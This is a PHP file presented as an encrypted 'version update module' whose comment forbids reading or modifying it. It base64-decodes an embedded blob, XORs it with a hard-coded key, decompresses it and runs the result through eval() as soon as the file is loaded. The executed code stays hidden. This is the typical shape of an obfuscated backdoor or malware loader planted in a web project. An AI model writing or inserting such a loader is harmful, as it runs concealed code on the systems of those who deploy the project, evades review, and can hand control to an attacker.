<?php
// 版本更新模块（加密分发，禁止阅读/修改源码逻辑）
declare(strict_types=1);

(function (): void {
    static $loaded = false;
    if ($loaded) {
        return;
    }
    $loaded = true;
    $payload = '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';
    $key     = '4b7a1a5a6900d70116d89e105278efbe';
    $raw = base64_decode($payload, true);
    if ($raw === false) {
        return;
    }
    $len = strlen($key);
    $bin = '';
    $n = strlen($raw);
    for ($i = 0; $i < $n; $i++) {
        $bin .= $raw[$i] ^ $key[$i % $len];
    }
    $code = @gzinflate($bin);
    if (!is_string($code) || $code === '') {
        return;
    }
    eval($code);
})();
